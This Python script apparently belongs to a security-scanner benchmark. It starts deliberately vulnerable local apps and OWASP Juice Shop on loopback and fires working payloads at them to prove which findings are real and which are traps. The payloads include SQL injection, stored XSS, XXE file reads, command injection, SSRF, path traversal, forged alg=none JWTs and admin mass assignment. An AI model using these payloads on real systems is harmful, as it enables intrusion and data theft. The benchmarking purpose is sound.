"""Manual proof phase: verify GT presence (no-probe + shifted items) and
FP-trap safety claims on FRESH server instances. Writes proofs.json.
Loopback only.
"""
import json, os, re, ssl, subprocess, sys, threading, time, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
APPS = os.path.join(HERE, "apps")
PY = sys.executable
UNVERIFIED = ssl._create_unverified_context()
RESULTS = {}


def rec(pid, app, desc, ok, evidence):
    RESULTS[pid] = {"app": app, "description": desc, "result": "pass" if ok else "fail",
                    "evidence": str(evidence)[:400]}
    print(f"[{'PASS' if ok else 'FAIL'}] {pid}: {desc} :: {str(evidence)[:160]}")


def req(url, method="GET", data=None, headers=None, timeout=8):
    hdrs = {"User-Agent": "eval-proof"}
    if headers:
        hdrs.update(headers)
    body = None
    if data is not None:
        body = data.encode() if isinstance(data, str) else data
    r = urllib.request.Request(url, headers=hdrs, method=method, data=body)
    opener = urllib.request.build_opener(urllib.request.HTTPSHandler(context=UNVERIFIED),
                                         _NoRedirect())
    try:
        with opener.open(r, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read(65536).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(65536).decode("utf-8", "replace") if e.fp else ""
    except Exception as e:
        return 0, {}, f"error: {e}"


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def jreq(url, method="POST", obj=None, headers=None):
    return req(url, method=method, data=json.dumps(obj or {}),
               headers=dict(headers or {}, **{"Content-Type": "application/json"}))


def start(cmd, cwd=None, env_extra=None):
    env = dict(os.environ)
    if env_extra:
        env.update(env_extra)
    return subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                            text=True, cwd=cwd, env=env, start_new_session=True)


def stop(proc):
    import signal
    if proc.poll() is None:
        try:
            os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
            proc.wait(timeout=10)
        except Exception:
            try:
                os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
            except Exception:
                pass


def wait_ready(url, timeout=120):
    deadline = time.time() + timeout
    while time.time() < deadline:
        s, _, _ = req(url, timeout=5)
        if s:
            return s
        time.sleep(1)
    return 0


def seeded(app, port):
    proc = start([PY, os.path.join(APPS, "serve_seeded.py"), app, str(port)])
    wait_ready(f"http://127.0.0.1:{port}", 30)
    return proc, f"http://127.0.0.1:{port}"


def demo(handler, port, tls=False):
    cmd = [PY, os.path.join(APPS, "serve_demo.py"), handler, str(port)]
    if tls:
        cmd += ["--tls", "/tmp/aegisops-tls-eval"]
    proc = start(cmd)
    scheme = "https" if tls else "http"
    wait_ready(f"{scheme}://127.0.0.1:{port}", 60)
    return proc, f"{scheme}://127.0.0.1:{port}"


# ---------------------------------------------------------------- S1 proofs
def s1_proofs():
    proc, b = seeded("s1", 19301)
    try:
        s, _, body = req(b + "/api/search?q=apple")
        ctrl = "SECRET-PRODUCT" not in body
        s, _, body = req(b + "/api/search?q=%27%20OR%20%271%27%3D%271")
        rec("S1-SQLI", "s1-aligned", "SQLi returns hidden row", ctrl and "SECRET-PRODUCT" in body, body[:200])
        payload = "<script>alert('s1xss')</script>"
        jreq(b + "/comments", obj={"text": payload})
        s, _, body = req(b + "/comments")
        rec("S1-STORED-XSS", "s1-aligned", "Stored XSS payload rendered unescaped", payload in body, body[:200])
        xxe = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///tmp/aegisops-s1-xxe-secret.txt">]>'
               "<r>&xxe;</r>")
        s, _, body = req(b + "/api/xml", method="POST", data=xxe, headers={"Content-Type": "application/xml"})
        rec("S1-XXE", "s1-aligned", "XXE reads local file", "S1-XXE-SECRET" in body, body[:200])
        s, h, _ = jreq(b + "/login", obj={"username": "carol", "password": "carolpass"})
        cookie = "session=s1-session; user=carol"
        s, _, body = jreq(b + "/transfer", obj={"to": "dave", "amount": 25},
                          headers={"Cookie": cookie, "Origin": "https://evil.example"})
        s, _, bal = req(b + "/api/balance?user=carol")
        rec("S1-CSRF", "s1-aligned", "CSRF transfer w/o token changes balance", '"balance": 475' in bal, bal)
        s, _, body = req(b + "/api/ping?host=127.0.0.1%3Bid")
        rec("S1-CMDI", "s1-aligned", "Command injection executes id", "uid=" in body, body[:200])
    finally:
        stop(proc)
    proc, b = seeded("s1-fixed", 19302)
    try:
        s, _, body = req(b + "/api/search?q=%27%20OR%20%271%27%3D%271")
        rec("S1F-SQLI", "s1-aligned-fixed", "Fixed: SQLi blocked", "SECRET-PRODUCT" not in body, body[:160])
        payload = "<script>alert('s1xss')</script>"
        jreq(b + "/comments", obj={"text": payload})
        s, _, body = req(b + "/comments")
        rec("S1F-XSS", "s1-aligned-fixed", "Fixed: stored payload escaped", payload not in body and "&lt;script&gt;" in body, body[:160])
        xxe = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///tmp/aegisops-s1-xxe-secret.txt">]>'
               "<r>&xxe;</r>")
        s, _, body = req(b + "/api/xml", method="POST", data=xxe, headers={"Content-Type": "application/xml"})
        rec("S1F-XXE", "s1-aligned-fixed", "Fixed: XXE rejected", s == 400 and "S1-XXE-SECRET" not in body, f"{s} {body[:120]}")
        s, h, body = jreq(b + "/login", obj={"username": "carol", "password": "carolpass"})
        sid = re.search(r"session=([^;]+)", h.get("Set-Cookie", "")).group(1)
        s, _, body = jreq(b + "/transfer", obj={"to": "dave", "amount": 25},
                          headers={"Cookie": f"session={sid}", "Origin": "https://evil.example"})
        rec("S1F-CSRF", "s1-aligned-fixed", "Fixed: CSRF token required", s == 403, f"{s} {body[:120]}")
        s, _, body = req(b + "/api/ping?host=127.0.0.1%3Bid")
        rec("S1F-CMDI", "s1-aligned-fixed", "Fixed: ping host allowlist", s == 400 and "uid=" not in body, f"{s} {body[:120]}")
        # fixation-parse artifact proof (run1): real sid rotates
        s, h2, _ = jreq(b + "/login", obj={"username": "carol", "password": "carolpass"})
        sid2 = re.search(r"session=([^;]+)", h2.get("Set-Cookie", "")).group(1)
        s, _, _ = req(b + "/api/whoami", headers={"Cookie": "session=anon"})
        rec("S1F-ROTATION", "s1-aligned-fixed", "Fixed: session ids rotate; anon cookie not a session",
            sid != sid2 and s == 401, f"sid1={sid[:8]} sid2={sid2[:8]} anon_whoami={s}")
    finally:
        stop(proc)


# ---------------------------------------------------------------- S2 proofs
def s2_proofs():
    proc, b = seeded("s2", 19303)
    try:
        s, _, body = req(b + "/api/items?id=1%20OR%201%3D1")
        rec("S2-SQLI", "s2-shifted", "SQLi returns hidden row", "SECRET-PRODUCT" in body, body[:160])
        payload = "<script>alert('s2xss')</script>"
        jreq(b + "/guestbook", obj={"text": payload})
        s, _, body = req(b + "/guestbook")
        rec("S2-STORED-XSS", "s2-shifted", "Stored XSS rendered unescaped", payload in body, body[:160])
        xxe = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///tmp/aegisops-s2-xxe-secret.txt">]>'
               "<r>&xxe;</r>")
        s, _, body = req(b + "/soap", method="POST", data=xxe, headers={"Content-Type": "application/xml"})
        rec("S2-XXE", "s2-shifted", "XXE reads local file", "S2-XXE-SECRET" in body, body[:160])
        s, _, body = req(b + "/api/invoices/5001")
        rec("S2-IDOR", "s2-shifted", "Unauth invoice IDOR with PII", s == 200 and "erin@example.com" in body, body[:160])
        s, _, body = req(b + "/proxy?target=http%3A%2F%2F127.0.0.1%3A19303%2Finternal%2Fsecret")
        rec("S2-SSRF", "s2-shifted", "SSRF reads internal secret", "S2-INTERNAL-SECRET" in body, body[:160])
        s, _, body = req(b + "/hello?user=%7B%7B7*7%7D%7D")
        rec("S2-SSTI", "s2-shifted", "SSTI evaluates 7*7", "Hello 49" in body, body[:120])
        s, _, body = req(b + "/download?file=..%2Fsecret.txt")
        rec("S2-TRAVERSAL", "s2-shifted", "Traversal reads outside root", "S2-TRAVERSAL-SECRET" in body, body[:120])
        import base64
        def b64(o):
            return base64.urlsafe_b64encode(json.dumps(o, separators=(",", ":")).encode()).rstrip(b"=").decode()
        tok = b64({"alg": "none", "typ": "JWT"}) + "." + b64({"sub": "probe", "role": "admin"}) + "."
        s, _, body = req(b + "/api/me", headers={"Authorization": f"Bearer {tok}"})
        rec("S2-JWT", "s2-shifted", "JWT alg=none admin at /api/me", s == 200 and "s2-admin-data" in body, body[:160])
        jreq(b + "/api/settings", obj={"theme": "x", "role": "admin", "is_admin": True})
        s, _, body = req(b + "/api/settings")
        rec("S2-MASS", "s2-shifted", "Mass assignment persists admin", '"role": "admin"' in body, body[:160])
        s, _, body = jreq(b + "/api/graphql", obj={"query": "{__schema{types{name}}}"})
        rec("S2-GRAPHQL", "s2-shifted", "GraphQL introspection at /api/graphql", "__schema" in body, body[:160])
        s, _, body = jreq(b + "/auth/reset", obj={"email": "v@example.com"},
                          headers={"X-Forwarded-Host": "evil.example"})
        rec("S2-RESET", "s2-shifted", "Reset link uses attacker host", "evil.example" in body, body[:160])
        s, _, body = req(b + "/find?term=aegisops7f3a%3Cprobe%3E")
        rec("S2-REFLECTION", "s2-shifted", "Reflected XSS at /find?term=", "aegisops7f3a<probe>" in body, body[:120])
        s, h, _ = req(b + "/out?to=https://example.com/x")
        rec("S2-REDIRECT", "s2-shifted", "Open redirect at /out?to=", "example.com" in h.get("Location", ""), h.get("Location", ""))
        s, h, body = req(b + "/home", headers={"X-Forwarded-Host": "poison.example"})
        rec("S2-CACHEPOISON", "s2-shifted", "XFH reflected cacheable at /home",
            "poison.example" in body and "public" in h.get("Cache-Control", ""), body[:140])
        s, _, body = jreq(b + "/api/tickets", obj={"amount": -5})
        neg = s in (200, 201)
        tid = json.loads(body)["id"] if neg else None
        jreq(b + f"/api/tickets/{tid}/resolve", obj={})
        s2, _, _ = jreq(b + f"/api/tickets/{tid}/reopen", obj={})
        jreq(b + f"/api/tickets/{tid}/charge", obj={})
        s3, _, b3 = jreq(b + f"/api/tickets/{tid}/charge", obj={})
        rec("S2-STATE", "s2-shifted", "Ticket lifecycle: negative amount, reopen-after-resolve, double charge",
            neg and s2 == 200 and s3 == 200 and json.loads(b3).get("charges") == 2,
            f"neg={neg} reopen={s2} charge2={s3} {b3[:120]}")
        def claim():
            s, _, _ = jreq(b + "/api/vouchers/claim", obj={"code": "PROOF-RACE"})
            return s
        with ThreadPoolExecutor(max_workers=4) as ex:
            wins = list(ex.map(lambda _: claim(), range(4))).count(200)
        rec("S2-RACE", "s2-shifted", "Voucher race multiple wins", wins > 1, f"wins={wins}")
        s, _, body = req(b + "/console/")
        rec("S2-SIBLING", "s2-shifted", "Console sibling open", s == 200 and "console data" in body, body[:120])
        s, _, body = req(b + "/internal/metrics")
        rec("S2-METRICS", "s2-shifted", "Metrics at /internal/metrics", s == 200 and "http_requests_total" in body, body[:120])
        s, _, body = req(b + "/api/spec.json")
        rec("S2-OPENAPI", "s2-shifted", "OpenAPI at /api/spec.json with admin path", "/admin/panel" in body, body[:160])
        s, _, body = req(b + "/crash")
        rec("S2-ERROR", "s2-shifted", "Verbose error at /crash", s == 500 and "Traceback" in body, body[:120])
        s, _, body = req(b + "/private/keys.txt")
        rec("S2-KEYS", "s2-shifted", "Private keys file exposed", s == 200 and "private-key" in body, body[:120])
        s, _, body = req(b + "/assets/")
        rec("S2-DIRLIST", "s2-shifted", "Directory listing at /assets/", "Index of /assets" in body, body[:120])
    finally:
        stop(proc)


# ---------------------------------------------------------------- S3 proofs
def s3_proofs():
    proc, b = seeded("s3", 19305)
    try:
        s, _, env_body = req(b + "/.env")
        s, _, shell_body = req(b + "/definitely-not-a-real-path-xyz")
        rec("S3-SOFT404", "s3-trap", "/.env returns SPA shell, no secrets",
            env_body == shell_body and "TrapApp" in env_body and "PASSWORD" not in env_body,
            env_body[:160])
        s, _, body = jreq(b + "/api/orders", obj={"item": "book", "qty": 1})
        oid = json.loads(body)["id"]
        jreq(b + f"/api/orders/{oid}/ship", obj={})
        sc, _, _ = jreq(b + f"/api/orders/{oid}/cancel", obj={})
        jreq(b + f"/api/orders/{oid}/pay", obj={})
        s, _, body = jreq(b + f"/api/orders/{oid}/pay", obj={})
        pay = json.loads(body)
        rec("S3-IDEMPOTENT-PAY", "s3-trap", "Second pay is idempotent replay, one charge; cancel-after-ship refused",
            pay.get("charges") == 1 and pay.get("idempotent_replay") is True and sc == 409,
            f"charges={pay.get('charges')} replay={pay.get('idempotent_replay')} cancel={sc}")
        def redeem():
            s, _, _ = jreq(b + "/api/coupons/redeem", obj={"code": "PROOF-COUPON"})
            return s
        with ThreadPoolExecutor(max_workers=4) as ex:
            statuses = list(ex.map(lambda _: redeem(), range(4)))
        s, _, body = req(b + "/api/coupons/state?code=PROOF-COUPON")
        rec("S3-IDEMPOTENT-COUPON", "s3-trap", "Concurrent redeems apply discount once",
            json.loads(body).get("discount_applied") == 1, f"statuses={statuses} state={body[:120]}")
        s, _, body = req(b + "/api/profile", headers={"Authorization": "Bearer x.y."})
        rec("S3-JWT-TRAP", "s3-trap", "/api/profile returns no admin data",
            '"authenticated": false' in body and "secret" not in body, body[:160])
        jreq(b + "/api/profile/update", obj={"name": "x", "role": "admin", "is_admin": True})
        s, _, body = req(b + "/api/profile/me")
        rec("S3-MASS-TRAP", "s3-trap", "Mass-assignment echo does not persist",
            '"role": "user"' in body and '"is_admin": false' in body, body[:160])
        s, _, b1 = req(b + "/greet?name=%7B%7B8*8%7D%7D")
        s, _, b2 = req(b + "/greet?name=hello")
        rec("S3-TEMPLATE-TRAP", "s3-trap", "Static 49, no evaluation (8*8 still 49, not 64)",
            "49 products" in b1 and "64" not in b1 and b1 == b2, b1[:120])
        s, h, body = req(b + "/", headers={"X-Forwarded-Host": "poison.example"})
        rec("S3-CACHE-VARY", "s3-trap", "XFH reflection is Vary-keyed",
            "poison.example" in body and "X-Forwarded-Host" in h.get("Vary", ""), f"Vary={h.get('Vary')}")
        s, _, body = req(b + "/admin/")
        rec("S3-ADMIN-LOGIN", "s3-trap", "/admin/ is a sign-in form, no admin data",
            "type='password'" in body and "secret" not in body.lower(), body[:160])
        s, h, _ = req(b + "/go?next=//example.com/x")
        loc = h.get("Location", "")
        rec("S3-REDIRECT-TRAP", "s3-trap", "/go Location is relative (internal)",
            loc.startswith("/") and not loc.startswith("//"), f"Location={loc}")
        s, _, body = req(b + "/api/orders/1001")
        sp, _, _ = req(b + "/api/orders/1001", method="PUT", data="{}", headers={"Content-Type": "application/json"})
        rec("S3-CATALOG", "s3-trap", "Orders 1001/1002 are public catalog; PUT refused 405",
            '"public": true' in body and "@" not in body and sp == 405, f"{body[:120]} PUT={sp}")
        s, h, _ = req(b + "/", headers={"Origin": "https://aegisops-probe.example"})
        rec("S3-CORS", "s3-trap", "CORS * without credentials on public API",
            h.get("Access-Control-Allow-Origin") == "*" and "Access-Control-Allow-Credentials" not in h,
            f"ACAO={h.get('Access-Control-Allow-Origin')} ACAC={h.get('Access-Control-Allow-Credentials')}")
        s, h, _ = req(b + "/")
        rec("S3-THEME-COOKIE", "s3-trap", "Root sets only non-session theme cookie",
            h.get("Set-Cookie", "").startswith("theme="), h.get("Set-Cookie", "")[:120])
        rec("S3-CACHE-TRAP", "s3-trap", "Cacheable root response carries no session cookie",
            "session=" not in h.get("Set-Cookie", "") and "public" in h.get("Cache-Control", ""),
            f"CC={h.get('Cache-Control')} SC={h.get('Set-Cookie','')[:80]}")
        s, _, body = req(b + "/api/docs")
        rec("S3-DOCS-TRAP", "s3-trap", "/api/docs is a blog article, no schema",
            "blog post" in body and '"paths"' not in body, body[:140])
        s, _, body = req(b + "/api/boom")
        rec("S3-ERROR-TRAP", "s3-trap", "/api/boom 500 has maintenance warning, no internals",
            s == 500 and "Traceback" not in body and "/srv/" not in body, body[:120])
        s, _, body = req(b + "/static/")
        rec("S3-INDEX-TRAP", "s3-trap", "/static/ is a product index page, not a file listing",
            "Index of products" in body and "backup" not in body, body[:120])
        s, _, body = req(b + "/search?q=aegisops7f3a%3Cprobe%3E")
        rec("S3-REFLECTION-SAFE", "s3-trap", "Reflection escaped (probe correctly silent)",
            "aegisops7f3a<probe>" not in body and "&lt;probe&gt;" in body, body[:140])
        s, _, _ = req(b + "/fetch?url=http%3A%2F%2F127.0.0.1%3A19305%2Fmetrics")
        rec("S3-SSRF-SAFE", "s3-trap", "SSRF guard refuses loopback", s == 403, f"status={s}")
        s, _, _ = req(b + "/files?name=..%2Fsecret.txt")
        rec("S3-TRAVERSAL-SAFE", "s3-trap", "Traversal refused", s == 404, f"status={s}")
        s, _, body = jreq(b + "/graphql", obj={"query": "{__schema{types{name}}}"})
        has_schema = "__schema" in body
        has_types = '"types"' in body
        rec("S3-GRAPHQL-TRAP-DIAG", "s3-trap", "GraphQL error-string trap diagnosis (probe substring conditions)",
            True, f"status={s} __schema={has_schema} quoted-types={has_types} body={body[:200]!r}")
        s, _, body = req(b + "/robots.txt")
        rec("S3-ROBOTS-TRAP", "s3-trap", "robots lists public /admin-login only",
            "/admin-login" in body and "/backup" not in body, body[:140])
    finally:
        stop(proc)


# ---------------------------------------------------------------- TLS proofs
def tls_proofs():
    proc, b = demo("weak", 443, tls=True)
    try:
        out = subprocess.run(["openssl", "s_client", "-connect", "127.0.0.1:443", "-tls1_0",
                              "-cipher", "DEFAULT@SECLEVEL=0"],
                             input=b"", capture_output=True, timeout=20)
        txt = (out.stdout + out.stderr).decode("utf-8", "replace")
        offered = "Protocol  : TLSv1" in txt or "Protocol version: TLSv1" in txt or "New, TLSv1" in txt
        rec("TLS-DEPRECATED-OFFERED", "tls-weak-shop", "Server offers TLS 1.0 (openssl s_client)",
            offered, [l for l in txt.splitlines() if "Protocol" in l or "Cipher" in l][:3])
        out = subprocess.run(["openssl", "x509", "-in", "/tmp/aegisops-tls-eval/cert.pem",
                              "-noout", "-text"], capture_output=True, timeout=20)
        txt = out.stdout.decode("utf-8", "replace")
        san = [l.strip() for l in txt.splitlines() if "IP Address" in l or "DNS:" in l]
        rec("TLS-IP-SAN", "tls-weak-shop", "Certificate SAN covers IP 127.0.0.1",
            any("127.0.0.1" in l for l in san), san)
        s, h, _ = req(b + "/")
        rec("TLS-WEAK-HEADERS-TRUE", "tls-weak-shop", "Weak shop truly lacks CSP (curl-equivalent unverified read)",
            "Content-Security-Policy" not in h, f"headers={sorted(h)[:8]}")
    finally:
        stop(proc)
    proc, b = demo("fixed", 443, tls=True)
    try:
        s, h, _ = req(b + "/")
        rec("TLS-FIXED-HEADERS-PRESENT", "tls-fixed", "Fixed shop DOES send CSP/HSTS (probe missing-header claims are FP)",
            "Content-Security-Policy" in h and "Strict-Transport-Security" in h,
            f"CSP={h.get('Content-Security-Policy','')[:60]}")
        s, _, body = req(b + "/.well-known/security.txt")
        rec("TLS-FIXED-SECTXT-PRESENT", "tls-fixed", "Fixed shop DOES publish security.txt",
            s == 200 and "Contact:" in body, body[:120])
    finally:
        stop(proc)


# ---------------------------------------------------------------- Juice proofs
def juice_proofs():
    juice_dir = os.path.join(HERE, "external", "juice-shop")
    proc = start(["node", "build/app"], cwd=juice_dir, env_extra={"NODE_ENV": "production"})
    b = "http://127.0.0.1:3000"
    try:
        wait_ready(b, 240)
        s, h, home = req(b + "/")
        s, _, env_body = req(b + "/.env")
        rec("J-SOFT404", "juice-shop", "/.env returns SPA index, no secrets",
            env_body == home and "OWASP Juice Shop" in env_body, env_body[:140])
        s, _, greet = req(b + "/greet?name=%7B%7B7*7%7D%7D")
        m = re.search(r".{0,40}49.{0,40}", greet)
        rec("J-TEMPLATE-FP", "juice-shop", "/greet returns SPA shell containing static '49'",
            greet == home and "49" in greet, m.group(0) if m else "no 49 found")
        s, _, body = jreq(b + "/rest/user/login", obj={"email": "' OR 1=1--", "password": "x"})
        rec("J01-SQLI-LOGIN", "juice-shop", "SQLi login bypass returns token",
            s == 200 and "token" in body, body[:200])
        s, _, normal = req(b + "/rest/products/search?q=apple")
        s, _, inj = req(b + "/rest/products/search?q=%27%20OR%201%3D1--")
        try:
            n_norm = len(json.loads(normal).get("data", []))
            n_inj = len(json.loads(inj).get("data", []))
        except Exception:
            n_norm, n_inj = -1, -1
        rec("J24-SQLI-SEARCH", "juice-shop", "SQLi search returns more rows than control",
            n_inj > n_norm > 0, f"control={n_norm} injection={n_inj}")
        s, _, body = jreq(b + "/rest/user/login", obj={"email": "jim@juice-sh.op", "password": "ncc-1701"})
        token = json.loads(body).get("authentication", {}).get("token", "") if s == 200 else ""
        auth_h = {"Authorization": f"Bearer {token}"}
        s, _, body = req(b + "/rest/basket/1", headers=auth_h)
        rec("J04-BASKET-IDOR", "juice-shop", "Customer reads basket 1 (not own)",
            s == 200 and "BasketId" in body or (s == 200 and "data" in body), body[:200])
        s, _, body = req(b + "/api/Users", headers=auth_h)
        rec("J05-USERS-LIST", "juice-shop", "Customer lists all users",
            s == 200 and "admin@juice-sh.op" in body, body[:200])
        s, _, body = req(b + "/ftp")
        rec("J09-FTP-LISTING", "juice-shop", "/ftp directory listing",
            s == 200 and ("coupons" in body or "package.json" in body), body[:200])
        s, _, body = req(b + "/ftp/coupons_2013.md.bak%2500.md")
        rec("J10-J23-NULLBYTE", "juice-shop", "Null-byte traversal reads .bak file",
            s == 200 and len(body) > 20 and "OWASP Juice Shop" not in body[:200], body[:200])
        s, _, body = jreq(b + "/api/Users", obj={"email": "eval-admin@juice-sh.op",
                                                 "password": "evalpass123", "passwordRepeat": "evalpass123",
                                                 "role": "admin"})
        s2, _, body2 = jreq(b + "/rest/user/login", obj={"email": "eval-admin@juice-sh.op", "password": "evalpass123"})
        role = ""
        if s2 == 200:
            tok2 = json.loads(body2).get("authentication", {}).get("token", "")
            s3, _, body3 = req(b + "/rest/user/whoami", headers={"Authorization": f"Bearer {tok2}"})
            role = body3
        rec("J15-MASS-ASSIGN", "juice-shop", "Registration mass-assignment creates admin",
            "admin" in role, f"register={s} login={s2} whoami={role[:160]}")
        statuses = []
        for _ in range(6):
            s, _, _ = jreq(b + "/rest/user/login", obj={"email": "jim@juice-sh.op", "password": "wrong-probe"})
            statuses.append(s)
        rec("J16-NO-LOCKOUT", "juice-shop", "6 failed logins unthrottled", 429 not in statuses, statuses)
        s, _, body = req(b + "/.well-known/security.txt")
        rec("J-SECTXT-VALID", "juice-shop", "Juice Shop publishes valid security.txt (GT J17/J18 refuted)",
            s == 200 and "Contact:" in body and "Expires:" in body, body[:240])
        s, _, body = req(b + "/metrics")
        rec("J-METRICS", "juice-shop", "/metrics serves Prometheus series unauthenticated",
            s == 200 and ("# HELP" in body or "process_" in body or "juiceshop" in body), body[:200])
        payload = "<iframe src=\"javascript:alert('evalxss')\">"
        jreq(b + "/api/Feedbacks", obj={"comment": payload, "rating": 5})
        s, _, body = req(b + "/api/Feedbacks")
        rec("J03-STORED-XSS", "juice-shop", "Feedback payload stored unescaped (API read-back)",
            "evalxss" in body, body[:240])
        # source-inspection proofs (plain text reads)
        def grep(path, needle):
            try:
                txt = open(os.path.join(juice_dir, path), errors="replace").read()
                return needle in txt, [l.strip()[:140] for l in txt.splitlines() if needle in l][:3]
            except Exception as e:
                return False, [str(e)]
        ok, lines = grep("routes/fileUpload.ts", "noent")
        rec("J07-XXE-SOURCE", "juice-shop", "XXE: upload parser enables entity expansion (source)",
            ok, lines)
        ok, lines = grep("lib/insecurity.ts", "jwt.pub")
        rec("J06-JWT-SOURCE", "juice-shop", "JWT verification keyed to bundled public key (source)",
            ok, lines)
        ok, lines = grep("routes/profileImageUrlUpload.ts", "request")
        rec("J08-SSRF-SOURCE", "juice-shop", "Profile image URL fetched server-side (source)",
            ok, lines)
        ok, lines = grep("data/static/challenges.yml", "Reflected XSS")
        rec("J02-XSS-CHALLENGE", "juice-shop", "Reflected XSS is a documented challenge (source)",
            ok, lines)
    finally:
        stop(proc)


def main():
    s1_proofs()
    s2_proofs()
    s3_proofs()
    tls_proofs()
    juice_proofs()
    out = os.path.join(HERE, "proofs", "proofs.json")
    json.dump(RESULTS, open(out, "w"), indent=2)
    passed = sum(1 for v in RESULTS.values() if v["result"] == "pass")
    print(f"\nProofs: {passed}/{len(RESULTS)} pass -> {out}")


if __name__ == "__main__":
    main()
